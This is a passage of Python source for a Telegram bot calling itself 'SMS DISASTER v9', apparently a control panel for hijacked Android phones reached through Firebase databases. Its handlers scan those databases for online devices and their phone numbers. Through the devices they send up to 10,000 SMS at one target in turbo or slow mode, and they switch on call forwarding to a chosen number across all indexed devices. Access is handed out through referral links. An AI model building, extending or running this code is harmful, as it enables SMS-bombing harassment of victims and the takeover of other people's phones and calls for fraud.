@dp.callback_query(F.data.startswith("dev_num:"))
async def cb_dev_num(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    parts=c.data.split(":"); dev_idx=int(parts[1]); ph_idx=int(parts[2])
    index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired.",reply_markup=kb_admin_home()); return
    phones=index[dev_idx].get("phones",[]); ph=phones[ph_idx] if ph_idx<len(phones) else "?"
    await c.message.edit_text(f"<b>📞 +91{ph}</b>\n<code>{BAR}</code>",
                              reply_markup=kb_num_action(dev_idx,ph_idx))

# ── SMS FLOW — ADMIN ──────────────────────────────────────────────────────────
@dp.callback_query(F.data=="sms_start")
async def cb_sms_start(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_SMS_TGT)
    await state.update_data(sms_to=None,sms_msg=None,sms_qty=100)
    await c.message.edit_text(
        f"<b>📨 Bulk SMS</b>\n<code>{BAR}</code>\nSend target number:\nExample: <code>919876543210</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

# SMS FLOW — USER (needs refer access)
@dp.callback_query(F.data=="user_sms")
async def cb_user_sms(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    if not _has_refer_access(c.from_user):
        bi=await bot.get_me()
        code=_refer_get_or_create(c.from_user.id,c.from_user.username or "")
        link=f"https://t.me/{bi.username}?start=ref_{code}"
        await c.message.edit_text(
            f"⛔ <b>Refer required to use Send Bulk SMS</b>\n<code>{BAR}</code>\n"
            f"Share your link — both get <b>{REFER_MINS} mins</b>:\n<code>{link}</code>",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]]),
            disable_web_page_preview=True); return
    await state.set_state(S.WAIT_SMS_TGT)
    await state.update_data(sms_to=None,sms_msg=None,sms_qty=100)
    await c.message.edit_text(
        f"<b>📨 Bulk SMS</b>\n<code>{BAR}</code>\nSend target number:\nExample: <code>919876543210</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.callback_query(F.data.startswith("sms_to:"))
async def cb_sms_to_num(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    parts=c.data.split(":"); dev_idx=int(parts[1]); ph_idx=int(parts[2])
    index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired.",reply_markup=kb_admin_home()); return
    phones=index[dev_idx].get("phones",[]); ph=phones[ph_idx] if ph_idx<len(phones) else None
    target=f"91{ph}" if ph else None
    await state.set_state(S.WAIT_SMS_MSG); await state.update_data(sms_to=target,sms_qty=100)
    await c.message.edit_text(f"<b>📨 SMS to +91{ph}</b>\n<code>{BAR}</code>\nSend the message:",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_SMS_TGT)
async def h_sms_tgt(m: types.Message, state: FSMContext):
    target=re.sub(r"[^0-9]","",m.text or "")
    if len(target)<10: await m.answer("⚠️ Invalid number. Try again:"); return
    await state.update_data(sms_to=target); await state.set_state(S.WAIT_SMS_MSG)
    await m.answer("✅ Target set. Send message text:")

@dp.message(S.WAIT_SMS_MSG)
async def h_sms_msg(m: types.Message, state: FSMContext):
    await state.update_data(sms_msg=m.text or ""); await state.set_state(S.WAIT_SMS_QTY)
    await m.answer("✅ Message set. Send quantity (1–10000):",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("100","qty:100"),_btn("500","qty:500"),_btn("1000","qty:1000")],
            [_btn("2500","qty:2500"),_btn("5000","qty:5000"),_btn("10000","qty:10000")],
            [_btn("❌ Cancel","home")]]))

@dp.callback_query(F.data.startswith("qty:"))
async def cb_qty(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    qty=int(c.data.split(":")[1]); await state.update_data(sms_qty=qty)
    data=await state.get_data(); await state.set_state(None)
    await c.message.edit_text(
        f"<b>📨 Ready</b>\n<code>{BAR}</code>\nTo: <code>{data.get('sms_to')}</code>\nQty: <b>{qty}</b>\nPick mode:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("⚡ Turbo","sms_exec:turbo"),_btn("🐢 Slow","sms_exec:slow")],
            [_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_SMS_QTY)
async def h_sms_qty(m: types.Message, state: FSMContext):
    try: qty=min(max(int(m.text.strip()),1),SMS_MAX)
    except: await m.answer("Send a number 1–10000."); return
    await state.update_data(sms_qty=qty)
    data=await state.get_data(); await state.set_state(None)
    await m.answer(
        f"<b>📨 Ready</b>\n<code>{BAR}</code>\nTo: <code>{data.get('sms_to')}</code>\nQty: <b>{qty}</b>\nPick mode:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("⚡ Turbo","sms_exec:turbo"),_btn("🐢 Slow","sms_exec:slow")],
            [_btn("❌ Cancel","home")]]))

@dp.callback_query(F.data.startswith("sms_exec:"))
async def cb_sms_exec(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    mode=c.data.split(":")[1]
    data=await state.get_data(); await state.clear()
    target=data.get("sms_to",""); msg=data.get("sms_msg",""); qty=data.get("sms_qty",100)
    index=_index_load()
    if not target or not msg:
        await c.message.edit_text("⚠️ Missing target or message.",reply_markup=_home_kb(c.from_user)); return
    if not index:
        await c.message.edit_text("⚠️ No online devices. Admin must scan first.",
                                  reply_markup=_home_kb(c.from_user)); return
    status_msg=await c.message.edit_text(
        f"🔥 Firing <b>{qty}</b> SMS → <code>{target}</code>\n"
        f"Mode: <b>{mode}</b> | Devices: <b>{len(index)}</b>")
    last_edit=time.time()
    async def _progress(sent,failed,rnd,total):
        nonlocal last_edit
        if time.time()-last_edit<2.5: return
        last_edit=time.time()
        pct=int(sent/total*100) if total else 0
        try:
            await status_msg.edit_text(
                f"🔥 <b>{sent}/{total}</b> ({pct}%)\n"
                f"✅ Sent: <b>{sent}</b>  ❌ Failed: <b>{failed}</b>  🔄 Round: <b>{rnd}</b>")
        except: pass
    sent,failed=await send_sms_bulk(target,msg,qty,mode,_progress)
    await status_msg.edit_text(
        f"<b>📨 Done</b>\n<code>{BAR}</code>\n"
        f"To: <code>{target}</code>\n✅ Sent: <b>{sent}</b>  ❌ Failed: <b>{failed}</b>",
        reply_markup=_home_kb(c.from_user))

# ── CALL FORWARDING (in progress) ─────────────────────────────────────────────
@dp.callback_query(F.data=="call_fwd")
async def cb_call_fwd(c: types.CallbackQuery):
    await c.answer()
    if not _has_refer_access(c.from_user):
        bi=await bot.get_me()
        code=_refer_get_or_create(c.from_user.id,c.from_user.username or "")
        link=f"https://t.me/{bi.username}?start=ref_{code}"
        await c.message.edit_text(
            f"⛔ <b>Refer required</b>\n<code>{BAR}</code>\n"
            f"Share your link — both get <b>{REFER_MINS} mins</b>:\n<code>{link}</code>",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]]),
            disable_web_page_preview=True); return
    index=_index_load()
    if not index:
        await c.message.edit_text(
            f"<b>📲 Call Forwarding</b>\n<code>{BAR}</code>\n"
            "⚠️ No online devices found.\nAsk admin to run a scan first.",
            reply_markup=kb_back_home()); return
    await c.message.edit_text(
        f"<b>📲 Call Forwarding</b>\n<code>{BAR}</code>\n"
        f"<b>{len(index)}</b> online devices ready.\n\nChoose action:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("✅ Activate Forward","cf_activate")],
            [_btn("❌ Deactivate Forward","cf_deactivate")],
            [_btn("🏠 Home","home")],
        ]))

@dp.callback_query(F.data=="cf_activate")
async def cb_cf_activate(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    await state.set_state(S.WAIT_CF_NUM)
    await state.update_data(cf_activate=True)
    await c.message.edit_text(
        f"<b>📲 Activate Call Forward</b>\n<code>{BAR}</code>\n"
        "Send the forward-to number:\nExample: <code>919876543210</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.callback_query(F.data=="cf_deactivate")
async def cb_cf_deactivate(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    index=_index_load()
    status_msg=await c.message.edit_text(
        f"⏳ Deactivating call forward on <b>{len(index)}</b> devices…")
    last_edit=time.time()
    async def _prog(ok,fail,done,total):
        nonlocal last_edit
        if time.time()-last_edit<2: return
        last_edit=time.time()
        pct=int(done/total*100) if total else 0
        try:
            await status_msg.edit_text(
                f"⏳ <b>{done}/{total}</b> ({pct}%)\n✅ Done: <b>{ok}</b>  ❌ Failed: <b>{fail}</b>")
        except: pass
    ok,fail=await send_call_forward("",False,0,_prog)
    await status_msg.edit_text(
        f"<b>📲 Call Forward Deactivated</b>\n<code>{BAR}</code>\n"
        f"✅ Success: <b>{ok}</b>  ❌ Failed: <b>{fail}</b>",
        reply_markup=_home_kb(c.from_user))

@dp.message(S.WAIT_CF_NUM)
async def h_cf_num(m: types.Message, state: FSMContext):
    num=re.sub(r"[^0-9+]","",m.text or "")
    if len(re.sub(r"[^0-9]","",num))<8:
        await m.answer("⚠️ Invalid number. Send again:"); return
    await state.update_data(cf_number=num)
    await state.set_state(S.WAIT_CF_SIM)
    await m.answer(
        f"<b>📲 Forward to: <code>{num}</code></b>\nChoose SIM:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("📶 SIM 1","cf_sim:1"), _btn("📶 SIM 2","cf_sim:2"), _btn("📶 Both","cf_sim:0")],
            [_btn("❌ Cancel","home")],
        ]))

@dp.callback_query(F.data.startswith("cf_sim:"))
async def cb_cf_sim(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    sim=int(c.data.split(":")[1])
    data=await state.get_data(); await state.clear()
    num=data.get("cf_number","")
    index=_index_load()
    sim_label={0:"Both SIMs",1:"SIM 1",2:"SIM 2"}[sim]
    status_msg=await c.message.edit_text(
        f"🔥 Activating call forward → <code>{num}</code>\n"
        f"SIM: <b>{sim_label}</b> | Devices: <b>{len(index)}</b>")
    last_edit=time.time()
    async def _prog(ok,fail,done,total):
        nonlocal last_edit
        if time.time()-last_edit<2: return
        last_edit=time.time()
        pct=int(done/total*100) if total else 0
        try:
            await status_msg.edit_text(
                f"🔥 <b>{done}/{total}</b> ({pct}%)\n✅ Done: <b>{ok}</b>  ❌ Failed: <b>{fail}</b>")
        except: pass
    ok,fail=await send_call_forward(num,True,sim,_prog)
    await status_msg.edit_text(
        f"<b>📲 Call Forward Activated</b>\n<code>{BAR}</code>\n"
        f"→ <code>{num}</code> | {sim_label}\n"
        f"✅ Success: <b>{ok}</b>  ❌ Failed: <b>{fail}</b>",
        reply_markup=_home_kb(c.from_user))

# ── MY REFER LINK ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="my_refer")
async def cb_my_refer(c: types.CallbackQuery):
    await c.answer()
    bi=await bot.get_me()
    code=_refer_get_or_create(c.from_user.id,c.from_user.username or "")
    link=f"https://t.me/{bi.username}?start=ref_{code}"
    exp=_user_expires_at(c.from_user)
    if _is_admin(c.from_user):
        exp_str="Permanent (admin)"
    elif exp>0:
        remaining=max(0,exp-int(time.time()))
        exp_str=f"Expires in {remaining//60}m {remaining%60}s"
    else:
        exp_str="No active access — share link to get access"
    await c.message.edit_text(
        f"<b>🔗 Your Referral Link</b>\n<code>{BAR}</code>\n"
        f"<code>{link}</code>\n\n"
        f"📢 Also join: {REFER_CHANNEL}\n"
        f"Both people get <b>{REFER_MINS} mins</b> access when link is used.\n\n"
        f"⏱ Your status: <i>{exp_str}</i>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_url_btn(f"📢 Join {REFER_CHANNEL}",f"https://t.me/{REFER_CHANNEL.lstrip('@')}")],
            [_btn("🏠 Home","home")]
        ]),
        disable_web_page_preview=True)

# ── USER ADD FIREBASE (channel gate, no refer needed) ─────────────────────────
@dp.callback_query(F.data=="user_fb_add")
async def cb_user_fb_add(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    # Check channel membership
    joined=await _check_channel(c.from_user.id)
    if not joined:
        await c.message.edit_text(
            f"<b>📲 Add Firebase</b>\n<code>{BAR}</code>\n"
            f"⛔ You must join <b>{REFER_CHANNEL}</b> to add a Firebase.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_url_btn(f"📢 Join {REFER_CHANNEL}",f"https://t.me/{REFER_CHANNEL.lstrip('@')}")],
                [_btn("✅ I joined — try again","user_fb_add")],
                [_btn("🏠 Home","home")],
            ])); return
    await state.set_state(S.WAIT_U_FB)
    await c.message.edit_text(
        f"<b>➕ Add Firebase</b>\n<code>{BAR}</code>\n"
        "Send your Firebase RTDB URL:\nExample: <code>https://project-default-rtdb.firebaseio.com</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_U_FB)
async def h_user_fb(m: types.Message, state: FSMContext):
    url=(m.text or "").strip(); await state.clear()
    r=_fb_add(url)
    if r=="added":
        await m.answer(
            "✅ Firebase added successfully!\n\n"
            "🙏 Thank you! Please ask the admin to scan your added Firebase.",
            reply_markup=kb_user_home())
    elif r=="duplicate":
        await m.answer("⚠️ This Firebase already exists.",reply_markup=kb_user_home())
    else:
        await m.answer("⚠️ Invalid Firebase URL. Try again.",reply_markup=kb_user_home())

# ── FIREBASE MANAGEMENT (admin) ───────────────────────────────────────────────
@dp.callback_query(F.data=="fb_list")
async def cb_fb_list(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    data=_fb_load()
    if not data:
        await c.message.edit_text("No Firebase sources.",reply_markup=kb_fb_panel()); return
    await c.message.edit_text(f"<b>🔥 Firebase Sources — {len(data)}</b>\n<code>{BAR}</code>",
                              reply_markup=kb_fb_list(data))

@dp.callback_query(F.data.startswith("fb_detail:"))
async def cb_fb_detail(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); data=_fb_load()
    if idx>=len(data): await c.message.edit_text("Not found.",reply_markup=kb_back_fb()); return
    fb=data[idx]; added=time.strftime("%Y-%m-%d",time.localtime(fb.get("added_at",0)))
    s=_sl(fb["url"]); online_c=len(s.get("online",[])); total_c=s.get("total",0)
    await c.message.edit_text(
        f"<b>🔥 {_short(fb['url'])}</b>\n<code>{BAR}</code>\n"
        f"<code>{fb['url']}</code>\nAdded: {added}\n"
        f"🟢 Online: <b>{online_c}</b>  📱 Total: <b>{total_c}</b>",
        reply_markup=kb_fb_detail(idx))

@dp.callback_query(F.data.startswith("fb_rm:"))
async def cb_fb_rm(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); data=_fb_load()
    if idx>=len(data): await c.message.edit_text("Not found.",reply_markup=kb_back_fb()); return
    name=_short(data[idx]["url"]); _fb_remove_idx(idx)
    await c.message.edit_text(f"✅ Removed <b>{name}</b>.",reply_markup=kb_fb_panel())

@dp.callback_query(F.data.startswith("fb_scan:"))
async def cb_fb_scan(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); data=_fb_load()
    if idx>=len(data): await c.message.edit_text("Not found.",reply_markup=kb_back_fb()); return
    fb_url=data[idx]["url"]
    await c.message.edit_text(f"⏳ Scanning <b>{_short(fb_url)}</b>…")
    result=await scan_firebase(fb_url)
    index=[e for e in _index_load() if e["fb_url"]!=fb_url]
    for entry in result.get("online",[]):
        if entry.get("phones"):
            index.append({"fb_url":fb_url,"cid":entry["cid"],"phones":entry["phones"]})
    _index_save(index)
    online_c=len(result.get("online",[]))
    lines=[f"<b>📡 {_short(fb_url)} — {online_c} online</b>",f"<code>{BAR}</code>"]
    for e in result.get("online",[]):
        ph=", ".join(f"+91{p}" for p in e["phones"]) or "—"
        lines.append(f"• <code>{ph}</code>")
    await c.message.edit_text("\n".join(lines),reply_markup=kb_fb_detail(idx))

@dp.callback_query(F.data=="fb_add")
async def cb_fb_add(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_FB_URL)
    await c.message.edit_text(
        "Send the Firebase RTDB URL.\nExample: <code>https://project-default-rtdb.firebaseio.com</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","fb_panel")]]))

@dp.message(S.WAIT_FB_URL)
async def h_fb_url(m: types.Message, state: FSMContext):
    if not _is_admin(m.from_user): await _deny_msg(m); return
    r=_fb_add((m.text or "").strip()); await state.clear()
    msgs={"added":"✅ Added.","duplicate":"⚠️ Already exists.","invalid":"⚠️ Invalid URL."}
    await m.answer(msgs[r],reply_markup=kb_fb_panel())

@dp.callback_query(F.data=="fb_bulk")
async def cb_fb_bulk(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_FB_TXT)
    await c.message.edit_text("Upload a <b>.txt file</b> — one Firebase URL per line.",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","fb_panel")]]))

@dp.message(S.WAIT_FB_TXT)
async def h_fb_txt(m: types.Message, state: FSMContext):
    if not _is_admin(m.from_user): await _deny_msg(m); return
    if not m.document: await m.answer("Upload a .txt file."); return
    await state.clear()
    file=await bot.get_file(m.document.file_id)
    buf=await bot.download_file(file.file_path)
    lines=buf.read().decode("utf-8",errors="ignore").splitlines()
    added=dup=inv=0
    for line in lines:
        line=line.strip()
        if not line: continue
        r=_fb_add(line)
        if r=="added": added+=1
        elif r=="duplicate": dup+=1
        else: inv+=1
    await m.answer(f"<b>📄 Bulk Import</b>\n<code>{BAR}</code>\n"
                   f"✅ Added: <b>{added}</b>\n⏭ Duplicate: <b>{dup}</b>\n❌ Invalid: <b>{inv}</b>",
                   reply_markup=kb_fb_panel())

@dp.callback_query(F.data=="fb_dead")
async def cb_fb_dead(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    if not _dead_urls:
        await c.message.edit_text("No dead Firebases tracked.\nRun a scan first.",
                                  reply_markup=kb_fb_panel()); return
    removed=_fb_remove_urls(list(_dead_urls)); _dead_urls.clear()
    await c.message.edit_text(f"🗑 Removed <b>{removed}</b> dead Firebase source(s).",
                              reply_markup=kb_fb_panel())

@dp.callback_query(F.data=="fb_dedup")
async def cb_fb_dedup(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    removed=_fb_dedup()
    await c.message.edit_text(f"🔁 Removed <b>{removed}</b> duplicate(s).",reply_markup=kb_fb_panel())

# ── AUTH USERS ────────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="auth_list")
async def cb_auth_list(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    data=_auth_load()
    if not data:
        await c.message.edit_text(
            f"<b>👥 Auth Users</b>\n<code>{BAR}</code>\nNo users added.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn("➕ Add User","auth_add"),_btn("🔙 Admin","admin_panel")]])); return
    await c.message.edit_text(f"<b>👥 Auth Users — {len(data)}</b>\n<code>{BAR}</code>",
                              reply_markup=kb_auth_list(data))

@dp.callback_query(F.data=="auth_add")
async def cb_auth_add(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_AUTH_UN)
    await c.message.edit_text("Send Telegram <b>@username</b> (permanent access).",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","admin_panel")]]))

@dp.message(S.WAIT_AUTH_UN)
async def h_auth_un(m: types.Message, state: FSMContext):
    if not _is_admin(m.from_user): await _deny_msg(m); return
    un=(m.text or "").strip().lstrip("@"); await state.clear()
    if not un: await m.answer("Invalid.",reply_markup=kb_admin_panel()); return
    _auth_add_manual(un)
    await m.answer(f"✅ @{un} authorized (permanent).",reply_markup=kb_admin_panel())

@dp.callback_query(F.data.startswith("auth_rm:"))
async def cb_auth_rm(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    idx=int(c.data.split(":")[1]); un=_auth_remove_idx(idx)
    if un: await c.message.edit_text(f"✅ Removed @{un}.",reply_markup=kb_admin_panel())
    else:  await c.message.edit_text("Not found.",reply_markup=kb_back_admin())

# ── HEALTH ────────────────────────────────────────────────────────────────────
async def _health(r): return _web.Response(text="ok")

async def _start_web():
    app=_web.Application()
    app.router.add_get("/",_health); app.router.add_get("/health",_health)
    runner=_web.AppRunner(app); await runner.setup()
    port=int(os.getenv("PORT",10000))
    await _web.TCPSite(runner,"0.0.0.0",port).start()
    log.info(f"Health :{port}")

async def _main():
    log.info(f"SMS DISASTER v9 | admin={ADMIN_ID} | key={FIREBASE_KEY} | ch={REFER_CHANNEL}")
    await bot.delete_webhook(drop_pending_updates=True)
    await dp.start_polling(bot)

async def _run_all():
    await asyncio.gather(_start_web(),_main())

if __name__=="__main__":
    try: asyncio.run(_run_all())
    except (KeyboardInterrupt,SystemExit): pass
    except Exception as e: log.error(f"Fatal: {e}\n{traceback.format_exc()}")
